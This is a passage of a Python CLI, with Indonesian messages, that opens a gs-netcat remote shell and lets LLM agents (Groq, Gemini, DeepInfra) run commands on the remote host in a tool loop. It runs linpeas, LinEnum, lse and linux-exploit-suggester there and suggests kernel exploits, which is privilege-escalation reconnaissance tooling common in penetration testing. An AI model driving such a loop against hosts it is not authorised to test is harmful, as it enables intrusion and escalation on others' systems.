                "Silakan rangkum hasil analisis (termasuk potensi kerentanan dan rekomendasi) secara singkat."
            )
            history.append({"role": "user", "content": follow_up})
            _prune_history(history)
            thread.append({"role": "user", "parts": [{"text": follow_up}]})
            continue

        text = text_combined or "[Gemini tidak mengembalikan teks]"
        _print_assistant_message(text)
        history.append({"role": "assistant", "content": text})
        _prune_history(history)
        thread.append({"role": "model", "parts": [{"text": text}]})
        return


def _prompt_loop(args: Optional[argparse.Namespace] = None) -> None:
    args = args or argparse.Namespace(
        run=None,
        agent=None,
        model=None,
        secret=None,
        gsexec_shell=None,
        gs_netcat=None,
    )

    # Load config
    _load_config()
    groq_client = _build_groq_client()
    groq_model = get_config("models.groq_model", DEFAULT_MODEL_NAME)
    gemini_model_name = get_config("models.gemini_model", DEFAULT_GEMINI_MODEL)
    deepinfra_model = get_config("models.deepinfra_model", "meta-llama/Meta-Llama-3-70B-Instruct")
    requested_agent = (args.agent or get_config("models.default_agent", "groq")).lower()
    if requested_agent not in AGENT_PROFILES:
        requested_agent = "groq"
    current_agent = requested_agent
    gemini_model: Any = None
    gemini_thread: List[Dict[str, Any]] = []
    deepinfra_client: Any = None

    # Override model dari command line args jika ada
    if args.model:
        if _get_backend(current_agent) == "groq":
            groq_model = args.model
        elif _get_backend(current_agent) == "gemini":
            gemini_model_name = args.model
        elif _get_backend(current_agent) == "deepinfra":
            deepinfra_model = args.model

    def ensure_gemini_model() -> Optional[Any]:
        nonlocal gemini_model
        if genai is None:
            print(
                f"{C.YELLOW}[!] Agent Gemini membutuhkan paket 'google-generativeai'. "
                "Pasang dengan:\n    pip install google-generativeai"
                f"{C.RESET}"
            )
            return None
        if gemini_model is None:
            api_key = get_config("api_keys.gemini_api_key", "").strip()
            if not api_key:
                print(
                    f"{C.YELLOW}[!] Variabel lingkungan GEMINI_API_KEY belum disetel."
                    f"\n    setx GEMINI_API_KEY \"your_api_key\"{C.RESET}"
                )
                return None
            genai.configure(api_key=api_key)
            gemini_model = genai.GenerativeModel(
                model_name=gemini_model_name,
                system_instruction=_get_system_prompt("gemini"),
                tools=GEMINI_TOOLS,
            )
        return gemini_model

    gsexec_secret = (args.secret or get_config("gsexec.secret", "")).strip()
    gsexec_shell = args.gsexec_shell or get_config("gsexec.shell", DEFAULT_GSEXEC_SHELL)
    gs_netcat = args.gs_netcat or get_config("gsexec.gs_netcat", DEFAULT_GSNETCAT_BINARY)

    remote = GsexecClient(gsexec_secret, gsexec_shell, gs_netcat)
    try:
        with Spinner(
            f"{C.CYAN}🔐 Menyiapkan sesi gsexec [shell={gsexec_shell}, gs-netcat={gs_netcat}]{C.RESET}"
        ):
            remote.connect()
    except RemoteExecutionError as exc:
        print(f"{C.RED}[!] {exc}{C.RESET}")
        return

    history: List[Dict[str, Any]] = [{"role": "system", "content": _get_system_prompt(current_agent)}]
    _log_history("system", history[0]["content"])

    pending_auto_prompt: Optional[str] = args.run
    script_mode = bool(args.run)

    try:
            while True:
                if pending_auto_prompt is not None:
                    user_input = pending_auto_prompt
                    pending_auto_prompt = None
                    print(f"{C.CYAN}[*] Prompt otomatis: {user_input}{C.RESET}")
                else:
                    try:
                        user_input = input(_render_user_prefix()).strip()
                    except (EOFError, KeyboardInterrupt):
                        print(f"\n{C.YELLOW}[*] Sampai jumpa!{C.RESET}")
                        return

                if not user_input:
                    continue

                lowered = user_input.lower()
                if lowered in {"/exit", "exit", "quit"}:
                    print(f"{C.YELLOW}[*] Sampai jumpa!{C.RESET}")
                    return

                if lowered.startswith("/agent"):
                    parts = user_input.split(maxsplit=1)
                    if len(parts) == 1:
                        if console and Table:
                            table = Table(title="Agent Tersedia", box=None)
                            table.add_column("Nama", style="cyan")
                            table.add_column("Fitur", style="magenta")
                            for key, profile in AGENT_PROFILES.items():
                                style = "bold green" if current_agent == key else ""
                                table.add_row(key, profile["description"], style=style)
                            console.print(table)
                        else:
                            print(
                                f"[*] Agent saat ini: {C.GREEN}{current_agent}{C.RESET}. "
                                f"Tersedia: {', '.join(AGENT_PROFILES.keys())}."
                            )
                        continue
                    desired = parts[1].strip().lower()
                    if desired not in AGENT_PROFILES:
                        print(f"{C.YELLOW}[!] Agent '{desired}' tidak dikenal.{C.RESET}")
                        continue
                    if desired == current_agent:
                        print(f"[*] Agent sudah {C.GREEN}{desired}{C.RESET}.")
                        continue
                    if _get_backend(desired) == "gemini":
                        if ensure_gemini_model() is None:
                            print(f"{C.YELLOW}[!] Tetap menggunakan agent {current_agent}.{C.RESET}")
                            continue
                        current_agent = "gemini"
                        gemini_thread = []
                        print(
                            f"{C.GREEN}[*] Agent diganti ke Gemini ({gemini_model_name}). "
                            f"Fitur gsexec ReAct aktif melalui Gemini tools.{C.RESET}"
                        )
                    elif _get_backend(desired) == "deepinfra":
                        try:
                            deepinfra_client = _build_deepinfra_client()
                            current_agent = "deepinfra"
                            print(
                                f"{C.GREEN}[*] Agent diganti ke DeepInfra (model {deepinfra_model}). "
                                f"Fitur gsexec ReAct aktif.{C.RESET}"
                            )
                        except SystemExit:
                            print(f"{C.YELLOW}[!] Tetap menggunakan agent {current_agent}.{C.RESET}")
                            continue
                    else:
                        current_agent = "groq"
                        print(
                            f"{C.GREEN}[*] Agent diganti ke Groq (model {groq_model}). "
                            f"Fitur gsexec ReAct aktif.{C.RESET}"
                        )
                    new_prompt = _get_system_prompt(current_agent)
                    history = [{"role": "system", "content": new_prompt}]
                    _log_history("system", new_prompt)
                    continue

                # --- PERUBAHAN: Logika /model yang diperbarui ---
                if lowered.startswith("/model"):
                    parts = user_input.split(maxsplit=1)
                    
                    if _get_backend(current_agent) == "deepinfra":
                        # --- Logika untuk agent DEEPINFRA ---
                        if len(parts) == 1:
                            print(f"[*] Agent saat ini: {C.CYAN}DeepInfra{C.RESET}")
                            print(f"[*] Model saat ini: {C.GREEN}{deepinfra_model}{C.RESET}")
                            print(f"[*] Model yang disarankan (gunakan {C.YELLOW}/model <nama>{C.RESET}):")
                            print("    - meta-llama/Meta-Llama-3-70B-Instruct")
                            print("    - meta-llama/Meta-Llama-3-8B-Instruct")
                            print("    - mistralai/Mistral-7B-Instruct-v0.2")
                            print("    - google/gemma-7b-it")
                            continue
                        else:
                            deepinfra_model = _handle_model_switch(user_input, deepinfra_model)
                            deepinfra_client = None  # Paksa muat ulang
                            try:
                                deepinfra_client = _build_deepinfra_client()
                            except SystemExit:
                                current_agent = "groq"
                                print(
                                    f"{C.YELLOW}[!] Kembali ke agent Groq karena DeepInfra tidak siap.{C.RESET}"
                                )
                            continue
                    elif _get_backend(current_agent) == "gemini":
                        # --- Logika untuk agent GEMINI ---
                        if len(parts) == 1:
                            # User hanya mengetik /model
                            print(f"[*] Agent saat ini: {C.CYAN}Gemini{C.RESET}")
                            print(f"[*] Model saat ini: {C.GREEN}{gemini_model_name}{C.RESET}")
                            print(f"[*] Model yang disarankan (gunakan {C.YELLOW}/model <nama>{C.RESET}):")
                            if console and Table:
                                table = Table(box=None, padding=(0, 2))
                                table.add_column("Model Gemini", style="magenta")
                                for model_name in SUGGESTED_GEMINI_MODELS:
                                    table.add_row(model_name)
                                console.print(table)
                            else:
                                for model_name in SUGGESTED_GEMINI_MODELS:
                                    print(f"    - {model_name}")
                            continue
                        else:
                            # User mengetik /model <nama_model>
                            gemini_model_name = _handle_model_switch(user_input, gemini_model_name)
                            gemini_model = None # Paksa muat ulang
                            if ensure_gemini_model() is None:
                                current_agent = "groq"
                                print(
                                    f"{C.YELLOW}[!] Kembali ke agent Groq karena model Gemini tidak siap.{C.RESET}"
                                )
                                gemini_thread = []
                                continue
                            gemini_thread = [] # Reset history/thread
                            continue
                    else:
                        # --- Logika untuk agent GROQ (default) ---
                        if len(parts) == 1:
                            # User hanya mengetik /model
                            print(f"[*] Agent saat ini: {C.CYAN}Groq{C.RESET}")
                            print(f"[*] Model saat ini: {C.GREEN}{groq_model}{C.RESET}")
                            print(f"[*] Model yang disarankan (gunakan {C.YELLOW}/model <nama>{C.RESET}):")
                            if console and Table:
                                table = Table(box=None, padding=(0, 2))
                                table.add_column("Model Groq", style="magenta")
                                for model_name in SUGGESTED_GROQ_MODELS:
                                    table.add_row(model_name)
                                console.print(table)
                            else:
                                for model_name in SUGGESTED_GROQ_MODELS:
                                    print(f"    - {model_name}")
                            continue
                        else:
                            # User mengetik /model <nama_model>
                            if _get_backend(current_agent) == "groq":
                                groq_model = _handle_model_switch(user_input, groq_model)
                            elif _get_backend(current_agent) == "deepinfra":
                                deepinfra_model = _handle_model_switch(user_input, deepinfra_model)
                            continue
                # --- AKHIR PERUBAHAN /model ---

                if lowered == "/reset":
                    history = [{"role": "system", "content": _get_system_prompt(current_agent)}]
                    _log_history("system", _get_system_prompt(current_agent))
                    gemini_thread = []
                    print(f"{C.YELLOW}[*] Percakapan direset.{C.RESET}")
                    continue
                    
                # Siapkan pesan user sebelum dimodifikasi oleh perintah khusus
                user_message = {"role": "user", "content": user_input}
                _log_history("user", user_input)

                local_response: Optional[str] = None
                if _is_os_query(user_input):
                    try:
                        local_response = _handle_os_request(remote)
                    except Exception as exc:
                        local_response = (
                            f"Tidak dapat mengambil informasi OS secara otomatis: {exc}"
                        )

                if local_response is not None:
                    history.append(user_message)
                    _prune_history(history)

                    if _get_backend(current_agent) == "gemini":
                        gemini_thread.append({"role": "user", "parts": [{"text": user_input}]})
                        gemini_thread.append({"role": "model", "parts": [{"text": local_response}]})

                    _print_assistant_message(local_response)
                    _log_history("assistant", local_response)
                    history.append({"role": "assistant", "content": local_response})
                    _prune_history(history)
                    if script_mode:
                        return
                    continue

                if _is_exploit_suggester_request(user_input):
                    try:
                        suggester_output = _run_linux_exploit_suggester(remote)
                    except Exception as exc:
                        suggester_output = (
                            f"Terjadi kesalahan saat menjalankan linux-exploit-suggester: {exc}"
                        )

                    history.append(user_message)
                    _prune_history(history)

                    if _get_backend(current_agent) == "gemini":
                        gemini_thread.append({"role": "user", "parts": [{"text": user_input}]})
                        gemini_thread.append({"role": "model", "parts": [{"text": suggester_output}]})

                    _print_assistant_message(suggester_output)
                    _log_history("assistant", suggester_output)
                    history.append({"role": "assistant", "content": suggester_output})
                    _prune_history(history)
                    if script_mode:
                        return
                    continue

                if _is_linpeas_request(user_input):
                    options_text = _extract_keyword_arguments(user_input, LINPEAS_KEYWORDS)
                    linpeas_response = _run_linpeas_formatted(remote, options_text or None)

                    history.append(user_message)
                    _prune_history(history)

                    if _get_backend(current_agent) == "gemini":
                        gemini_thread.append({"role": "user", "parts": [{"text": user_input}]})
                        gemini_thread.append({"role": "model", "parts": [{"text": linpeas_response}]})

                    _print_assistant_message(linpeas_response)
                    _log_history("assistant", linpeas_response)
                    history.append({"role": "assistant", "content": linpeas_response})
                    _prune_history(history)
                    if script_mode:
                        return
                    continue

                if _is_linenum_request(user_input):
                    options_text = _extract_keyword_arguments(user_input, LINENUM_KEYWORDS)
                    linenum_response = _run_linenum_formatted(remote, options_text or None)

                    history.append(user_message)
                    _prune_history(history)

                    if _get_backend(current_agent) == "gemini":
                        gemini_thread.append({"role": "user", "parts": [{"text": user_input}]})
                        gemini_thread.append({"role": "model", "parts": [{"text": linenum_response}]})

                    _print_assistant_message(linenum_response)
                    _log_history("assistant", linenum_response)
                    history.append({"role": "assistant", "content": linenum_response})
                    _prune_history(history)
                    if script_mode:
                        return
                    continue

                if _is_lse_request(user_input):
                    options_text = _extract_keyword_arguments(user_input, LSE_KEYWORDS)
                    lse_response = _run_lse_formatted(remote, options_text or None)

                    history.append(user_message)
                    _prune_history(history)

                    if _get_backend(current_agent) == "gemini":
                        gemini_thread.append({"role": "user", "parts": [{"text": user_input}]})
                        gemini_thread.append({"role": "model", "parts": [{"text": lse_response}]})

                    _print_assistant_message(lse_response)
                    _log_history("assistant", lse_response)
                    history.append({"role": "assistant", "content": lse_response})
                    _prune_history(history)
                    if script_mode:
                        return
                    continue

                if _is_additional_exploit_request(user_input):
                    suggestion = _suggest_external_exploits(LAST_KERNEL_VERSION)

                    history.append(user_message)
                    _prune_history(history)

                    if _get_backend(current_agent) == "gemini":
                        gemini_thread.append({"role": "user", "parts": [{"text": user_input}]})
                        gemini_thread.append({"role": "model", "parts": [{"text": suggestion}]})

                    _print_assistant_message(
                        suggestion,
                        title="exploit suggestions",
                        style="green",
                    )
                    history.append({"role": "assistant", "content": suggestion})
                    _prune_history(history)
                    if script_mode:
                        return
                    continue

                model_instance = None
                if _get_backend(current_agent) == "gemini":
                    model_instance = ensure_gemini_model()
                    if model_instance is None:
                        current_agent = "groq"
                    else:
                        gemini_thread.append({"role": "user", "parts": [{"text": user_input}]})

                history.append(user_message)
                _prune_history(history)

                if _get_backend(current_agent) == "gemini" and model_instance is not None:
                    try:
                        with Spinner(f"{C.CYAN}🤖 Gemini sedang menulis respons...{C.RESET}"):
                            _gemini_react_response(
                                model_instance,
                                gemini_thread,
                                history,
                                remote,
                            )
                    except Exception as exc:
                        gemini_thread.pop()
                        message = str(exc)
                        if "API Key not found" in message or "API_KEY_INVALID" in message:
                            print(
                                f"{C.RED}[!] Gemini menolak kunci API. Pastikan GEMINI_API_KEY valid dan tidak kedaluwarsa.{C.RESET}"
                            )
                        else:
                            print(f"{C.RED}[!] Gagal meminta respons Gemini: {message}{C.RESET}")
                        print(f"{C.YELLOW}[*] Beralih kembali ke agent Groq.{C.RESET}")
                        current_agent = "groq"
                        gemini_thread = []
                    finally:
                        _prune_history(history)
                    if script_mode:
                        return
                    continue

                # --- PERUBAHAN: Loop ReAct (Reason-Act) yang di-refactor ---
                # Tentukan client dan model berdasarkan backend
                if _get_backend(current_agent) == "deepinfra":
                    if deepinfra_client is None:
                        try:
                            deepinfra_client = _build_deepinfra_client()
                        except SystemExit:
                            print(f"{C.YELLOW}[!] Beralih ke agent Groq karena DeepInfra tidak siap.{C.RESET}")
                            current_agent = "groq"
                    active_client = deepinfra_client
                    active_model = deepinfra_model
                else:
                    active_client = groq_client
                    active_model = groq_model
                
                while True:
                    try:
                        _prune_history(history)
                        completion = _request_completion(
                            active_client, history, active_model, use_tools=True, stream=False
                        )
                    except Exception as exc:
                        print(f"{C.RED}[!] Gagal meminta respons model: {exc}{C.RESET}")
                        break
                    
                    choice = completion.choices[0]
                    assistant_msg = _message_to_dict(choice.message)
                    history.append(assistant_msg)
                    _prune_history(history)

                    tool_calls = assistant_msg.get("tool_calls", [])

                    if tool_calls:
                        tool_result_messages, extra_msgs = _handle_tool_calls(
                            tool_calls, remote
                        )
                        history.extend(tool_result_messages)
                        _prune_history(history)
                        for message in extra_msgs:
                            _print_assistant_message(
                                message,
                                title="sudo alert",
                                style="yellow",
                            )
                            history.append({"role": "assistant", "content": message})
                            _prune_history(history)
                        continue

                    history.pop()
                    final_assistant_msg = _stream_final_response(active_client, history, active_model)
                    history.append(final_assistant_msg)
                    _prune_history(history)
                    break

                if script_mode:
                    return
    finally:
        remote.close()
        print(f"[*] Sesi gsexec ditutup.")


def main() -> None:
    parser = argparse.ArgumentParser(description="Remote Agent CLI / GUI")
    parser.add_argument(
        "--gui",
        action="store_true",
        help="Jalankan versi GUI (Graphical User Interface).",
    )
    parser.add_argument(
        "--run",
        help="Jalankan satu prompt dan keluar (script mode).",
    )
    parser.add_argument(
        "--agent",
        choices=list(AGENT_PROFILES.keys()),
        help="Pilih agent awal (default: lingkungan DEFAULT_AGENT atau groq).",
    )
    parser.add_argument(
        "--model",
        help="Override nama model untuk agent saat ini.",
    )
    parser.add_argument(
        "--secret",
        help="Secret untuk gsexec (override variabel lingkungan GSEXEC_SECRET).",
    )
    parser.add_argument(
        "--gsexec-shell",
        help="Path atau nama shell untuk menjalankan fungsi gsexec (override GSEXEC_SHELL).",
    )
    parser.add_argument(
        "--gs-netcat",
        dest="gs_netcat",
        help="Path atau nama executable gs-netcat (override GSNETCAT_BINARY).",
    )
    args = parser.parse_args()

    # Launch GUI if requested
    if args.gui:
        try:
            import client_gui
            client_gui.main()
        except ImportError as e:
            print(
                f"{C.RED}[!] Gagal memuat GUI: {e}{C.RESET}\n"
                f"{C.YELLOW}[*] Pastikan file client_gui.py ada di direktori yang sama.{C.RESET}",
                file=sys.stderr,
            )
            raise SystemExit(1)
        return

    _print_header()
    _print_intro()
    _prompt_loop(args)


if __name__ == "__main__":
    main()